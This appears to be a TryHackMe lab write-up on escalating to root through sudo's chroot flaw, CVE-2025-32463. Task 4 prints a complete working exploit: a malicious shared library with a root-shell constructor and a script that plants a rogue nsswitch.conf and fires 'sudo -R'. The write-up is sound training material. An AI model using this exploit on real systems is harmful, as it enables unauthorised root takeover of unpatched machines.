# Day 21: Top of the Stairs

**Room:** https://tryhackme.com/room/privilegeescalation-aoc2026-2owxuuuvpt

## Objectives

- What privilege escalation is, and why a low-privilege foothold isn't the same as controlling a machine.
- How trusted, privileged Linux components can become the route to root.
- How to enumerate a machine to find and confirm a weakness before exploiting it.
- How to escalate from an ordinary user to root, verify it, and understand the defense.

---

## Task 1 - The Final Stand Begins

I started both virtual machines given in the task.

![Virtual environment set up with the VMs running](screenshots/1-environment-setup.png)

---

## Task 2 - From Foothold to Root

**Q:** What is the name of the all-powerful Linux account, the one with user ID 0 that can read, write, or run anything on the machine?

**A:** `r**t`

**Q:** The Baron Samedit flaw abused the very command people trust to safely run things as an administrator. What is that command?

**A:** `s**o`

**Q:** When the SUID bit is set on a program, it runs with the privileges of the file's ___, not the person who launched it. Fill in the blank with one word.

**A:** `o***r`

**Q:** Moving straight up from an ordinary account to the admin account, rather than sideways into another account at the same permission level, is called ___ privilege escalation. Fill in the blank with one word.

**A:** `v******l`

---

## Task 3 - Finding the Weakness

**Q:** Log in as `bandit-hunter` over SSH and run `sudo --version`. What sudo version is installed on Techo's box?

**A:** `1.9.15p5`

```bash
ssh bandit-hunter@<target-ip>
sudo --version
```

![sudo --version showing 1.9.15p5](screenshots/2-sudo-version.png)

**Q:** Which sudo command-line option does CVE-2025-32463 abuse to escalate to root?

**A:** `--c****t`

**Q:** The exploit places a malicious configuration file inside the fake root directory so that sudo loads an attacker-supplied library as root. What is the filename of that configuration file?

**A:** `n*******.***f`

**Q:** Which sudo release fixed CVE-2025-32463, and is therefore the version you would upgrade to in order to defend against it?

**A:** `1.*.***1`

---

## Task 4 - The Climb

**Q:** Run the exploit, confirm you are root with `id`, and read `/root/flag.txt` to complete Techo's takedown.

The home folder had two files: `exploit.sh` and `library.c`.

```c
__attribute__((constructor)) void woot(void) {
    setreuid(0,0);
    setregid(0,0);
    chdir("/");
    execl("/bin/bash", "/bin/bash", NULL);
}
```

`library.c` has one function marked as a **constructor**, meaning it runs automatically the instant the library is loaded, before any other code gets a chance to run. That function calls `setreuid(0,0)` and `setregid(0,0)` to become root, then launches `/bin/bash`.

```bash
#!/bin/bash
SRC_DIR=$(dirname "$(readlink -f "$0")")
STAGE=$(mktemp -d /tmp/sudowoot.XXXXXX)
cd "$STAGE" || exit 1
mkdir -p woot/etc libnss_
cp /etc/group woot/etc/group
echo "passwd: /woot1337" > woot/etc/nsswitch.conf
gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 "$SRC_DIR/library.c"
sudo -R woot woot
```

`exploit.sh` does this, step by step:

1. Creates a scratch directory and builds a fake root inside it, copying `/etc/group` in so group lookups keep resolving normally.
2. Plants a malicious `nsswitch.conf` in that fake root that tells the system to look up passwords from a directory we own.
3. Compiles `library.c` into a rogue shared object named to match that lookup.
4. Fires the trigger: `sudo -R woot woot`, pointing sudo's chroot resolution (`-R`) at our fake root so it loads the rogue library, and its constructor runs with root's privileges.

![Running the exploit, confirming root with id, and reading the flag](screenshots/3-exploit-root-flag.png)

After running `./exploit.sh`, the prompt changed from `$` to `#`. `$` marks a normal user and `#` marks the root user. To be sure, I ran `id`, which returned UID and GID `0`, confirming the privilege escalation worked.

```bash
./exploit.sh
id
cd /root
cat flag.txt
```

I then navigated to `/root` and used `cat` to read the flag from `flag.txt`.
